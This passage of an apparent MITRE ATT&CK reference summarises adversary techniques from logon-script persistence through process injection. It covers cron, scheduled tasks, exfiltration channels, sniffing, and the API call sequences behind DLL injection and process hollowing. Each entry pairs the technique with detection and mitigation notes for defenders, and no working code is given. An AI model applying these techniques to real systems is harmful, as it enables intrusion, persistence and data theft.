Adversaries may use Windows logon scripts automatically executed at logon initialization to establish persistence. Windows allows logon scripts to be run whenever a specific user or group of users log into a system. This is done via adding a path to a script to the HKCU\Environment\UserInitMprLogonScript Registry key.
Adversaries may use these scripts to maintain persistence on a single system. Depending on the access configuration of the logon scripts, either local credentials or an administrator account may be necessary.
Detect: Detects adversary use of logon script configuration via Group Policy or user object attributes, followed by script execution post-authentication.
Prevent:
- Restrict Registry Permissions: Ensure proper permissions are set for Registry hives to prevent users from modifying keys for logon scripts that may lead to persistence.
Read more: https://attack.mitre.org/techniques/T1037/001

## T1037.002: Boot or Logon Initialization Scripts: Login Hook
names: t1037.002; login hook
Tactic: persistence, privilege escalation
Adversaries may use a Login Hook to establish persistence executed upon user logon. A login hook is a plist file that points to a specific script to execute with root privileges upon user logon. The plist file is located in the /Library/Preferences/com.apple.loginwindow.plist file and can be modified using the defaults command-line utility. This behavior is the same for logout hooks where a script can be executed upon user logout. All hooks require administrator permissions to modify or create hooks.
Adversaries can add or insert a path to a malicious script in the com.apple.loginwindow.plist file, using the LoginHook or LogoutHook key-value pair. The malicious script is executed upon the next user login. If a login hook already exists, adversaries can add additional commands to an existing login hook. There can be only one login and logout hook on a system at a time.
Detect: Detection of persistent login hooks configured via defaults or plist modifications that result in execution of scripts or binaries at user login, breaking expected parent-child process lineage.
Prevent:
- Restrict File and Directory Permissions: Restrict write access to logon scripts to specific administrators.
Read more: https://attack.mitre.org/techniques/T1037/002

## T1037.003: Boot or Logon Initialization Scripts: Network Logon Script
names: t1037.003; network logon script
Tactic: persistence, privilege escalation
Adversaries may use network logon scripts automatically executed at logon initialization to establish persistence. Network logon scripts can be assigned using Active Directory or Group Policy Objects. These logon scripts run with the privileges of the user they are assigned to. Depending on the systems within the network, initializing one of these scripts could apply to more than one or potentially all systems.
Adversaries may use these scripts to maintain persistence on a network. Depending on the access configuration of the logon scripts, either local credentials or an administrator account may be necessary.
Detect: Correlates Group Policy updates that configure network logon scripts with subsequent remote file execution behaviors triggered by user logons to identify potential persistence or execution chains tied to adversarial manipulation of logon scripts.
Prevent:
- Restrict File and Directory Permissions: Restrict write access to logon scripts to specific administrators.
Read more: https://attack.mitre.org/techniques/T1037/003

## T1037.004: Boot or Logon Initialization Scripts: RC Scripts
names: t1037.004; rc scripts
Tactic: persistence, privilege escalation
Adversaries may establish persistence by modifying RC scripts, which are executed during a Unix-like system’s startup. These files allow system administrators to map and start custom services at startup for different run levels. RC scripts require root privileges to modify.
Adversaries may establish persistence by adding a malicious binary path or shell commands to rc.local, rc.common, and other RC scripts specific to the Unix-like distribution. Upon reboot, the system executes the script's contents as root, resulting in persistence.
Detect: Detection of modified or newly created /etc/rc.local or /etc/init.d scripts followed by suspicious execution during system startup.
Prevent:
- Restrict File and Directory Permissions: Limit privileges of user accounts so only authorized users can edit the rc.common file.
Read more: https://attack.mitre.org/techniques/T1037/004

## T1037.005: Boot or Logon Initialization Scripts: Startup Items
names: t1037.005; startup items
Tactic: persistence, privilege escalation
Adversaries may use startup items automatically executed at boot initialization to establish persistence. Startup items execute during the final phase of the boot process and contain shell scripts or other executable files along with configuration information used by the system to determine the execution order for all startup items.
This is technically a deprecated technology (superseded by Launch Daemon), and thus the appropriate folder, /Library/StartupItems isn’t guaranteed to exist on the system by default, but does appear to exist by default on macOS Sierra. A startup item is a directory whose executable and configuration property list (plist), StartupParameters.plist, reside in the top-level directory.
Detect: Detects the modification or addition of Launch Agents or Startup Items to establish persistence.
Prevent:
- Restrict File and Directory Permissions: Since StartupItems are deprecated, preventing all users from writing to the /Library/StartupItems directory would prevent any startup items from getting registered.
Read more: https://attack.mitre.org/techniques/T1037/005

## T1039: Data from Network Shared Drive
names: t1039; data from network shared drive
Tactic: collection
Adversaries may search network shares on computers they have compromised to find files of interest. Sensitive data can be collected from remote systems via shared network drives (host shared directory, network file server, etc.) that are accessible from the current system prior to Exfiltration. Interactive command shells may be in use, and common functionality within cmd may be used to gather information.
Detect: Unusual access or copying of files from mounted network drives (e.g., NFS, CIFS/SMB) by user shells or scripts followed by large data transfer.
Read more: https://attack.mitre.org/techniques/T1039

## T1040: Network Sniffing
names: t1040; network sniffing
Tactic: credential access, discovery
Adversaries may passively sniff network traffic to capture information about an environment, including authentication material passed over the network. Network sniffing refers to using the network interface on a system to monitor or capture information sent over a wired or wireless connection. An adversary may place a network interface into promiscuous mode to passively access data in transit over the network, or use span ports to capture a larger amount of data.
Data captured via this technique may include user credentials, especially those sent over an insecure, unencrypted protocol. Techniques for name service resolution poisoning, such as Name Resolution Poisoning and SMB Relay, can also be used to capture credentials to websites, proxies, and internal systems by redirecting traffic to an adversary.
Detect: Correlates interface mode changes to promiscuous with execution of sniffing tools like tcpdump, tshark, or custom pcap libraries.
Prevent:
- User Account Management: In cloud environments, ensure that users are not granted permissions to create or modify traffic mirrors unless this is explicitly required.
- Multi-factor Authentication: Use multi-factor authentication wherever possible.
- Encrypt Sensitive Information: Ensure that all wired and/or wireless traffic is encrypted appropriately.
- Network Segmentation: Deny direct access of broadcasts and multicast sniffing, and prevent attacks such as Name Resolution Poisoning and SMB Relay
Read more: https://attack.mitre.org/techniques/T1040

## T1041: Exfiltration Over C2 Channel
names: t1041; exfiltration over c2 channel
Tactic: exfiltration
Adversaries may steal data by exfiltrating it over an existing command and control channel. Stolen data is encoded into the normal communications channel using the same protocol as command and control communications.
Detect: Monitors for processes reading sensitive files then immediately initiating unusual outbound connections or bulk transfer sessions over persistent sockets, particularly with encrypted or binary payloads.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
- Data Loss Prevention: Data loss prevention can detect and block sensitive data being sent over unencrypted protocols.
Read more: https://attack.mitre.org/techniques/T1041

## T1046: Network Service Discovery
names: t1046; network service discovery
Tactic: discovery
Adversaries may attempt to get a listing of services running on remote hosts and local network infrastructure devices, including those that may be vulnerable to remote software exploitation. Common methods to acquire this information include port, vulnerability, and/or wordlist scans using tools that are brought onto a system.
Within cloud environments, adversaries may attempt to discover services running on other cloud hosts. Additionally, if the cloud environment is connected to an on-premises environment, adversaries may be able to identify services running on non-cloud systems as well.
Detect: Detects use of network scanning utilities or scripts performing rapid connections to multiple services or hosts using auditd and netflow/pcap telemetry.
Prevent:
- Disable or Remove Feature or Program: Ensure that unnecessary ports and services are closed to prevent risk of discovery and potential exploitation.
- Network Intrusion Prevention: Use network intrusion detection/prevention systems to detect and prevent remote service scans.
- Network Segmentation: Ensure proper network segmentation is followed to protect critical servers and devices.
Read more: https://attack.mitre.org/techniques/T1046

## T1047: Windows Management Instrumentation
names: t1047; windows management instrumentation
Tactic: execution
Adversaries may abuse Windows Management Instrumentation (WMI) to execute malicious commands and payloads. WMI is designed for programmers and is the infrastructure for management data and operations on Windows systems. WMI is an administration feature that provides a uniform environment to access Windows system components.
The WMI service enables both local and remote access, though the latter is facilitated by Remote Services such as Distributed Component Object Model and Windows Remote Management. Remote WMI over DCOM operates using port 135, whereas WMI over WinRM operates over port 5985 when using HTTP and 5986 for HTTPS.
Detect: Detects adversarial abuse of WMI to execute local or remote commands via WMIC, PowerShell, or COM API through a multi-event chain: process creation, command execution, and corresponding network connection if remote.
Prevent:
- Privileged Account Management: Prevent credential overlap across systems of administrator and privileged accounts.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to block processes created by WMI commands from running.
- User Account Management: By default, only administrators are allowed to connect remotely using WMI.
- Execution Prevention: Use application control configured to block execution of wmic.exe if it is not required for a given system or network to prevent potential misuse by adversaries.
Read more: https://attack.mitre.org/techniques/T1047

## T1048: Exfiltration Over Alternative Protocol
names: t1048; exfiltration over alternative protocol
Tactic: exfiltration
Adversaries may steal data by exfiltrating it over a different protocol than that of the existing command and control channel. The data may also be sent to an alternate network location from the main command and control server.
Alternate protocols include FTP, SMTP, HTTP/S, DNS, SMB, or any other network protocol not being used as the main command and control channel. Adversaries may also opt to encrypt and/or obfuscate these alternate channels.
Exfiltration Over Alternative Protocol can be done using various common operating system utilities such as Net/SMB or FTP. On macOS and Linux curl may be used to invoke protocols such as HTTP/S or FTP/S to exfiltrate data from a system.
Detect: Detects file exfiltration using tools like curl, scp, or custom binaries over protocols such as FTP, HTTP/S, or DNS tunneling, especially outside baseline user behavior.
Prevent:
- Network Segmentation: Follow best practices for network firewall configurations to allow only necessary ports and traffic to enter and exit the network.
- Data Loss Prevention: Data loss prevention can detect and block sensitive data being uploaded via web browsers.
- Filter Network Traffic: Enforce proxies and use dedicated servers for services such as DNS and only allow those systems to communicate over respective ports/protocols, instead of all systems within a network.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary command and control infrastructure and malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1048

## T1048.001: Exfiltration Over Alternative Protocol: Exfiltration Over Symmetric Encrypted Non-C2 Protocol
names: t1048.001; exfiltration over symmetric encrypted non-c2 protocol
Tactic: exfiltration
Adversaries may steal data by exfiltrating it over a symmetrically encrypted network protocol other than that of the existing command and control channel. The data may also be sent to an alternate network location from the main command and control server.
Symmetric encryption algorithms are those that use shared or the same keys/secrets on each end of the channel. This requires an exchange or pre-arranged agreement/possession of the value used to encrypt and decrypt data.
Detect: Detects command-line utilities or scripts using encryption libraries or symmetric algorithms (e.g., OpenSSL AES, GPG, Python + PyCrypto) in conjunction with outbound file transfers or traffic to external destinations.
Prevent:
- Filter Network Traffic: Enforce proxies and use dedicated servers for services such as DNS and only allow those systems to communicate over respective ports/protocols, instead of all systems within a network.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary command and control infrastructure and malware can be used to mitigate activity at the network level.
- Network Segmentation: Follow best practices for network firewall configurations to allow only necessary ports and traffic to enter and exit the network.
Read more: https://attack.mitre.org/techniques/T1048/001

## T1048.002: Exfiltration Over Alternative Protocol: Exfiltration Over Asymmetric Encrypted Non-C2 Protocol
names: t1048.002; exfiltration over asymmetric encrypted non-c2 protocol
Tactic: exfiltration
Adversaries may steal data by exfiltrating it over an asymmetrically encrypted network protocol other than that of the existing command and control channel. The data may also be sent to an alternate network location from the main command and control server.
Asymmetric encryption algorithms are those that use different keys on each end of the channel. Also known as public-key cryptography, this requires pairs of cryptographic keys that can encrypt/decrypt data from the corresponding key. Each end of the communication channels requires a private key (only in the procession of that entity) and the public key of the other entity. The public keys of each entity are exchanged before encrypted communications begin.
Detect: Detects staged file access (e.g., archive or obfuscation), followed by an encrypted outbound connection (TLS/HTTPS) from unusual processes such as curl/wget, Python scripts, or custom binaries.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary command and control infrastructure and malware can be used to mitigate activity at the network level.
- Network Segmentation: Follow best practices for network firewall configurations to allow only necessary ports and traffic to enter and exit the network.
- Filter Network Traffic: Enforce proxies and use dedicated servers for services such as DNS and only allow those systems to communicate over respective ports/protocols, instead of all systems within a network.
- Data Loss Prevention: Data loss prevention can detect and block sensitive data being uploaded via web browsers.
Read more: https://attack.mitre.org/techniques/T1048/002

## T1048.003: Exfiltration Over Alternative Protocol: Exfiltration Over Unencrypted Non-C2 Protocol
names: t1048.003; exfiltration over unencrypted non-c2 protocol
Tactic: exfiltration
Adversaries may steal data by exfiltrating it over an un-encrypted network protocol other than that of the existing command and control channel. The data may also be sent to an alternate network location from the main command and control server.
Adversaries may opt to obfuscate this data, without the use of encryption, within network protocols that are natively unencrypted (such as HTTP, FTP, or DNS). This may include custom or publicly available encoding/compression algorithms (such as base64) as well as embedding data within protocol headers and fields.
Detect: Detects file access or compression utilities followed by outbound connections using curl, wget, ftp, or custom binaries communicating over unencrypted protocols.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary command and control infrastructure and malware can be used to mitigate activity at the network level.
- Data Loss Prevention: Data loss prevention can detect and block sensitive data being sent over unencrypted protocols.
- Filter Network Traffic: Enforce proxies and use dedicated servers for services such as DNS and only allow those systems to communicate over respective ports/protocols, instead of all systems within a network.
- Network Segmentation: Follow best practices for network firewall configurations to allow only necessary ports and traffic to enter and exit the network.
Read more: https://attack.mitre.org/techniques/T1048/003

## T1049: System Network Connections Discovery
names: t1049; system network connections discovery
Tactic: discovery
Adversaries may attempt to get a listing of network connections to or from the compromised system they are currently accessing or from remote systems by querying for information over the network.
An adversary who gains access to a system that is part of a cloud-based environment may map out Virtual Private Clouds or Virtual Networks in order to determine what systems and services are connected. The actions performed are likely the same types of discovery techniques depending on the operating system, but the resulting information may include details about the networked cloud environment relevant to the adversary's goals. Cloud providers may have different ways in which their virtual networks operate. Similarly, adversaries who gain access to network devices may also perform similar discovery activities to gather information about connected systems and services.
Detect: Detects use of netstat, ss, lsof, or custom shell scripts to list current network connections.
Read more: https://attack.mitre.org/techniques/T1049

## T1052: Exfiltration Over Physical Medium
names: t1052; exfiltration over physical medium
Tactic: exfiltration
Adversaries may attempt to exfiltrate data via a physical medium, such as a removable drive. In certain circumstances, such as an air-gapped network compromise, exfiltration could occur via a physical medium or device introduced by a user. Such media could be an external hard drive, USB drive, cellular phone, MP3 player, or other removable storage and processing device. The physical medium or device could be used as the final exfiltration point or to hop between otherwise disconnected systems.
Detect: Detects mounted external devices (via /media or /mnt) followed by large file read or copy operations by shell scripts, unauthorized users, or staging tools (e.g., tar, rsync).
Prevent:
- Data Loss Prevention: Data loss prevention can detect and block sensitive data being copied to physical mediums.
- Limit Hardware Installation: Limit the use of USB devices and removable media within a network.
- Disable or Remove Feature or Program: Disable Autorun if it is unnecessary.
Read more: https://attack.mitre.org/techniques/T1052

## T1052.001: Exfiltration Over Physical Medium: Exfiltration over USB
names: t1052.001; exfiltration over usb
Tactic: exfiltration
Adversaries may attempt to exfiltrate data over a USB connected physical device. In certain circumstances, such as an air-gapped network compromise, exfiltration could occur via a USB device introduced by a user. The USB device could be used as the final exfiltration point or to hop between otherwise disconnected systems.
Detect: Detects USB block device mount followed by file access in sensitive directories or high-volume copy operations by user-controlled processes.
Prevent:
- Disable or Remove Feature or Program: Disable Autorun if it is unnecessary.
- Limit Hardware Installation: Limit the use of USB devices and removable media within a network.
- Data Loss Prevention: Data loss prevention can detect and block sensitive data being copied to USB devices.
Read more: https://attack.mitre.org/techniques/T1052/001

## T1053: Scheduled Task/Job
names: t1053; scheduled task/job
Tactic: execution, persistence, privilege escalation
Adversaries may abuse task scheduling functionality to facilitate initial or recurring execution of malicious code. Utilities exist within all major operating systems to schedule programs or scripts to be executed at a specified date and time. A task can also be scheduled on a remote system, provided the proper authentication is met (ex: RPC and file and printer sharing in Windows environments). Scheduling a task on a remote system typically may require being a member of an admin or otherwise privileged group on the remote system.
Detect: Detects creation or modification of cron jobs via crontab, /etc/cron.* directories, or systemd timer units with execution by unusual users or non-standard intervals.
Prevent:
- User Account Management: Limit privileges of user accounts and remediate Privilege Escalation vectors so only authorized administrators can create scheduled tasks on remote systems.
- Operating System Configuration: Configure settings for scheduled tasks to force tasks to run under the context of the authenticated account instead of allowing them to run as SYSTEM.
- Restrict File and Directory Permissions: Restrict access by setting directory and file permissions that are not specific to users or privileged accounts.
- Privileged Account Management: Configure the Increase Scheduling Priority option to only allow the Administrators group the rights to schedule a priority process.
Read more: https://attack.mitre.org/techniques/T1053

## T1053.002: Scheduled Task/Job: At
names: t1053.002
Tactic: execution, persistence, privilege escalation
Adversaries may abuse the at utility to perform task scheduling for initial or recurring execution of malicious code. The at utility exists as an executable within Windows, Linux, and macOS for scheduling tasks at a specified time and date. Although deprecated in favor of Scheduled Task's schtasks in Windows environments, using at requires that the Task Scheduler service be running, and the user to be logged on as a member of the local Administrators group. In addition to explicitly running the at command, adversaries may also schedule a task with at by directly leveraging the Windows Management Instrumentation Win32_ScheduledJob WMI class.
Detect: Detects usage of at command to schedule jobs, followed by job execution and modification of job files under /var/spool/cron/atjobs.
Prevent:
- Operating System Configuration: Configure settings for scheduled tasks to force tasks to run under the context of the authenticated account instead of allowing them to run as SYSTEM.
- Audit: Toolkits like the PowerSploit framework contain PowerUp modules that can be used to explore systems for permission weaknesses in scheduled tasks that could be used to escalate privileges.
- User Account Management: Limit privileges of user accounts and remediate Privilege Escalation vectors so only authorized administrators can create scheduled tasks on remote systems.
- Privileged Account Management: Configure the Increase Scheduling Priority option to only allow the Administrators group the rights to schedule a priority process.
Read more: https://attack.mitre.org/techniques/T1053/002

## T1053.003: Scheduled Task/Job: Cron
names: t1053.003
Tactic: execution, persistence, privilege escalation
Adversaries may abuse the cron utility to perform task scheduling for initial or recurring execution of malicious code. The cron utility is a time-based job scheduler for Unix-like operating systems. The crontab file contains the schedule of cron entries to be run and the specified times for execution. Any crontab files are stored in operating system-specific file paths.
An adversary may use cron in Linux or Unix environments to execute programs at system startup or on a scheduled basis for Persistence. In ESXi environments, cron jobs must be created directly via the crontab file (e.g., /var/spool/cron/crontabs/root).
Detect: Detects creation or modification of crontab entries by non-root users or from abnormal parent processes, followed by the execution of uncommon binaries at scheduled intervals.
Prevent:
- Audit: Review changes to the cron schedule. cron execution can be reviewed within the /var/log directory.
- User Account Management: cron permissions are controlled by /etc/cron.allow and /etc/cron.deny.
Read more: https://attack.mitre.org/techniques/T1053/003

## T1053.005: Scheduled Task/Job: Scheduled Task
names: t1053.005; scheduled task
Tactic: execution, persistence, privilege escalation
Adversaries may abuse the Windows Task Scheduler to perform task scheduling for initial or recurring execution of malicious code. There are multiple ways to access the Task Scheduler in Windows. The schtasks utility can be run directly on the command line, or the Task Scheduler can be opened through the GUI within the Administrator Tools section of the Control Panel. In some cases, adversaries have used a .NET wrapper for the Windows Task Scheduler, and alternatively, adversaries have used the Windows netapi32 library and Windows Management Instrumentation (WMI) to create a scheduled task. Adversaries may also utilize the Powershell Cmdlet Invoke-CimMethod, which leverages WMI class PS_ScheduledTask to create a scheduled task via an XML path.
Detect: Detects the creation, modification, or deletion of scheduled tasks through Task Scheduler, WMI, PowerShell, or API-based methods followed by execution from svchost.exe or taskeng.exe.
Prevent:
- Privileged Account Management: Configure the Increase Scheduling Priority option to only allow the Administrators group the rights to schedule a priority process.
- User Account Management: Limit privileges of user accounts and remediate Privilege Escalation vectors so only authorized administrators can create scheduled tasks on remote systems.
- Audit: Toolkits like the PowerSploit framework contain PowerUp modules that can be used to explore systems for permission weaknesses in scheduled tasks that could be used to escalate privileges.
- Operating System Configuration: Configure settings for scheduled tasks to force tasks to run under the context of the authenticated account instead of allowing them to run as SYSTEM.
Read more: https://attack.mitre.org/techniques/T1053/005

## T1053.006: Scheduled Task/Job: Systemd Timers
names: t1053.006; systemd timers
Tactic: execution, persistence, privilege escalation
Adversaries may abuse systemd timers to perform task scheduling for initial or recurring execution of malicious code. Systemd timers are unit files with file extension .timer that control services. Timers can be set to run on a calendar event or after a time span relative to a starting point. They can be used as an alternative to Cron in Linux environments. Systemd timers may be activated remotely via the systemctl command line utility, which operates over SSH.
Each .timer file must have a corresponding .service file with the same name, e.g., example.timer and example.service. .service files are Systemd Service unit files that are managed by the systemd system and service manager. Privileged timers are written to /etc/systemd/system/ and /usr/lib/systemd/system while user level are written to ~/.config/systemd/user/.
Detect: Detects adversarial abuse of systemd timers by correlating file creation/modification of .timer and .service units in system directories with the execution of abnormal child processes launched by 'systemd' (PID 1), especially as root.
Prevent:
- Restrict File and Directory Permissions: Restrict read/write access to systemd .timer unit files to only select privileged users who have a legitimate need to manage system services.
- User Account Management: Limit user access to system utilities such as 'systemctl' or 'systemd-run' to users who have a legitimate need.
- Privileged Account Management: Limit access to the root account and prevent users from creating and/or modifying systemd timer unit files.
Read more: https://attack.mitre.org/techniques/T1053/006

## T1053.007: Scheduled Task/Job: Container Orchestration Job
names: t1053.007; container orchestration job
Tactic: execution, persistence, privilege escalation
Adversaries may abuse task scheduling functionality provided by container orchestration tools such as Kubernetes to schedule deployment of containers configured to execute malicious code. Container orchestration jobs run these automated tasks at a specific date and time, similar to cron jobs on a Linux system. Deployments of this type can also be configured to maintain a quantity of containers over time, automating the process of maintaining persistence within a cluster.
In Kubernetes, a CronJob may be used to schedule a Job that runs one or more containers to perform specific tasks. An adversary therefore may utilize a CronJob to schedule deployment of a Job that executes malicious code in various nodes within a cluster.
Detect: Detects abuse of container orchestration platforms (e.g., Kubernetes) where adversaries create CronJobs to maintain persistence or execute malicious Jobs across the cluster.
Prevent:
- User Account Management: Limit privileges of user accounts and remediate privilege escalation vectors so only authorized administrators can create container orchestration jobs.
- Privileged Account Management: Ensure containers are not running as root by default.
Read more: https://attack.mitre.org/techniques/T1053/007

## T1055: Process Injection
names: t1055; process injection
Tactic: stealth, privilege escalation
Adversaries may inject code into processes in order to evade process-based defenses as well as possibly elevate privileges. Process injection is a method of executing arbitrary code in the address space of a separate live process. Running code in the context of another process may allow access to the process's memory, system/network resources, and possibly elevated privileges. Execution via process injection may also evade detection from security products since the execution is masked under a legitimate process.
There are many different ways to inject code into a process, many of which abuse legitimate functionalities. These implementations exist for every major OS but are typically platform specific.
Detect: Detects ptrace- or memfd-based process injection through audit logs capturing system calls (e.g., ptrace, mmap) targeting running processes along with suspicious file descriptors or memory writes.
Prevent:
- Privileged Account Management: Utilize Yama (ex: /proc/sys/kernel/yama/ptrace_scope) to mitigate ptrace based process injection by restricting the use of ptrace to privileged users only.
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of process injection based on common sequences of behavior that occur during the injection process.
Read more: https://attack.mitre.org/techniques/T1055

## T1055.001: Process Injection: Dynamic-link Library Injection
names: t1055.001; dynamic-link library injection
Tactic: stealth, privilege escalation
Adversaries may inject dynamic-link libraries (DLLs) into processes in order to evade process-based defenses as well as possibly elevate privileges. DLL injection is a method of executing arbitrary code in the address space of a separate live process.
DLL injection is commonly performed by writing the path to a DLL in the virtual address space of the target process before loading the DLL by invoking a new thread. The write can be performed with native Windows API calls such as VirtualAllocEx and WriteProcessMemory, then invoked with CreateRemoteThread (which calls the LoadLibrary API responsible for loading the DLL).
Detect: Detects DLL injection through correlation of memory allocation and writing to remote process memory (e.g., VirtualAllocEx, WriteProcessMemory), followed by remote thread creation (e.g., CreateRemoteThread) that loads a suspicious or unsigned DLL using LoadLibrary or reflective loading.
Prevent:
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of process injection based on common sequences of behavior that occur during the injection process.
Read more: https://attack.mitre.org/techniques/T1055/001

## T1055.002: Process Injection: Portable Executable Injection
names: t1055.002; portable executable injection
Tactic: stealth, privilege escalation
Adversaries may inject portable executables (PE) into processes in order to evade process-based defenses as well as possibly elevate privileges. PE injection is a method of executing arbitrary code in the address space of a separate live process.
PE injection is commonly performed by copying code (perhaps without a file on disk) into the virtual address space of the target process before invoking it via a new thread. The write can be performed with native Windows API calls such as VirtualAllocEx and WriteProcessMemory, then invoked with CreateRemoteThread or additional code (ex: shellcode). The displacement of the injected code does introduce the additional requirement for functionality to remap memory references.
Detect: Detects PE injection through a behavioral sequence where one process opens (OpenProcess) a handle to another, allocates remote memory (VirtualAllocEx), writes a PE header (MZ) or shellcode (WriteProcessMemory), then initiates a new thread (CreateRemoteThread or NtCreateThreadEx) in that process—executing injected code in memory without touching disk.
Prevent:
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of process injection based on common sequences of behavior that occur during the injection process.
Read more: https://attack.mitre.org/techniques/T1055/002

## T1055.003: Process Injection: Thread Execution Hijacking
names: t1055.003; thread execution hijacking
Tactic: stealth, privilege escalation
Adversaries may inject malicious code into hijacked processes in order to evade process-based defenses as well as possibly elevate privileges. Thread Execution Hijacking is a method of executing arbitrary code in the address space of a separate live process.
Thread Execution Hijacking is commonly performed by suspending an existing process then unmapping/hollowing its memory, which can then be replaced with malicious code or the path to a DLL. A handle to an existing victim process is first created with native Windows API calls such as OpenThread. At this point the process can be suspended then written to, realigned to the injected code, and resumed via SuspendThread, VirtualAllocEx, WriteProcessMemory, SetThreadContext, then ResumeThread respectively.
This is very similar to Process Hollowing but targets an existing process rather than creating a process in a suspended state.
Detect: Detects hijacking of an existing thread (OpenThread) through a behavioral chain involving thread suspension (SuspendThread), memory modification (VirtualAllocEx + WriteProcessMemory), context manipulation (SetThreadContext), and thread resumption—all within another live process's address space (ResumeThread).
Prevent:
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of process injection based on common sequences of behavior that occur during the injection process.
Read more: https://attack.mitre.org/techniques/T1055/003

## T1055.004: Process Injection: Asynchronous Procedure Call
names: t1055.004; asynchronous procedure call
Tactic: stealth, privilege escalation
Adversaries may inject malicious code into processes via the asynchronous procedure call (APC) queue in order to evade process-based defenses as well as possibly elevate privileges. APC injection is a method of executing arbitrary code in the address space of a separate live process.
APC injection is commonly performed by attaching malicious code to the APC Queue of a process's thread. Queued APC functions are executed when the thread enters an alterable state. A handle to an existing victim process is first created with native Windows API calls such as OpenThread. At this point QueueUserAPC can be used to invoke a function (such as LoadLibrayA pointing to a malicious DLL).
Detect: Detects malicious injection behavior involving memory allocation, remote thread queuing via APC (e.g., QueueUserAPC), and altered thread context within another live process to execute unauthorized code under legitimate context.
Prevent:
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of process injection based on common sequences of behavior that occur during the injection process.
Read more: https://attack.mitre.org/techniques/T1055/004

## T1055.005: Process Injection: Thread Local Storage
names: t1055.005; thread local storage
Tactic: stealth, privilege escalation
Adversaries may inject malicious code into processes via thread local storage (TLS) callbacks in order to evade process-based defenses as well as possibly elevate privileges. TLS callback injection is a method of executing arbitrary code in the address space of a separate live process.
TLS callback injection involves manipulating pointers inside a portable executable (PE) to redirect a process to malicious code before reaching the code's legitimate entry point. TLS callbacks are normally used by the OS to set up and/or clean up data used by threads. Manipulating TLS callbacks may be performed by allocating and writing to specific offsets within a process’ memory space using other Process Injection techniques such as Process Hollowing.
Detect: Detects thread local storage (TLS) callback injection by monitoring memory modifications to PE headers and TLS directory structures during or after process hollowing events, followed by anomalous thread behavior prior to main entry point execution.
Prevent:
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of process injection based on common sequences of behavior that occur during the injection process.
Read more: https://attack.mitre.org/techniques/T1055/005

## T1055.008: Process Injection: Ptrace System Calls
names: t1055.008; ptrace system calls
Tactic: stealth, privilege escalation
Adversaries may inject malicious code into processes via ptrace (process trace) system calls in order to evade process-based defenses as well as possibly elevate privileges. Ptrace system call injection is a method of executing arbitrary code in the address space of a separate live process.
Detect: Detects ptrace-based process injection by correlating audit logs of ptrace syscalls, memory modifications (e.g., poketext, pokedata), and suspicious register manipulation on a target process not normally debugged by the originator.
Prevent:
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of process injection based on common sequences of behavior that occur during the injection process.
- Privileged Account Management: Utilize Yama (ex: /proc/sys/kernel/yama/ptrace_scope) to mitigate ptrace based process injection by restricting the use of ptrace to privileged users only.
Read more: https://attack.mitre.org/techniques/T1055/008

## T1055.009: Process Injection: Proc Memory
names: t1055.009; proc memory
Tactic: stealth, privilege escalation
Adversaries may inject malicious code into processes via the /proc filesystem in order to evade process-based defenses as well as possibly elevate privileges. Proc memory injection is a method of executing arbitrary code in the address space of a separate live process.
Detect: Detects adversary behavior where a process enumerates and modifies another process's memory using /proc/pid/maps and /proc/pid/mem files.
Prevent:
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of process injection based on common sequences of behavior that occur during the injection process.
- Restrict File and Directory Permissions: Restrict the permissions on sensitive files such as /proc/pid/maps or /proc/pid/mem.
Read more: https://attack.mitre.org/techniques/T1055/009

## T1055.011: Process Injection: Extra Window Memory Injection
names: t1055.011; extra window memory injection
Tactic: stealth, privilege escalation
Adversaries may inject malicious code into a process via Extra Window Memory (EWM) in order to evade process-based defenses as well as possibly elevate privileges. EWM injection is a method of executing arbitrary code in the address space of a separate live process.
Before creating a window, graphical Windows-based processes must register a windows class, which stipulates appearance and behavior (via windows procedures, which are functions that handle input/output of data). Registration of new windows classes can include a request for up to 40 bytes of EWM to be appended to the allocated memory of each instance of that class. This EWM is intended to store data specific to that window and has specific application programming interface (API) functions to set and get its value.
Detect: Detects adversary manipulation of Extra Window Memory (EWM) in a GUI process, where the attacker uses SetWindowLong or SetClassLong to redirect function pointers to injected shellcode stored in shared memory, then triggers execution via a window message like SendNotifyMessage.
Prevent:
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of process injection based on common sequences of behavior that occur during the injection process.
Read more: https://attack.mitre.org/techniques/T1055/011

## T1055.012: Process Injection: Process Hollowing
names: t1055.012; process hollowing
Tactic: stealth, privilege escalation
Adversaries may inject malicious code into suspended and hollowed processes in order to evade process-based defenses. Process hollowing is a method of executing arbitrary code in the address space of a separate live process.
Process hollowing is commonly performed by creating a process in a suspended state then unmapping/hollowing its memory, which can then be replaced with malicious code. A victim process can be created with native Windows API calls such as CreateProcess, which includes a flag to suspend the processes primary thread. At this point the process can be unmapped using APIs calls such as ZwUnmapViewOfSection or NtUnmapViewOfSection before being written to, realigned to the injected code, and resumed via VirtualAllocEx, WriteProcessMemory, SetThreadContext, then ResumeThread respectively.
Detect: Detects adversary use of suspended process creation, using the CREATE_SUSPENDED flag via CreateProcess, followed by unmapping the memory of the child process (NtUnmapViewOfSection) and replacing it with malicious code via VirtualAllocEx/WriteProcessMemory, then SetThreadContext and ResumeThread to begin execution within the hollowed process.
Prevent:
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of process injection based on common sequences of behavior that occur during the injection process.
Read more: https://attack.mitre.org/techniques/T1055/012

## T1055.013: Process Injection: Process Doppelgänging
names: t1055.013; process doppelgänging
Tactic: stealth, privilege escalation
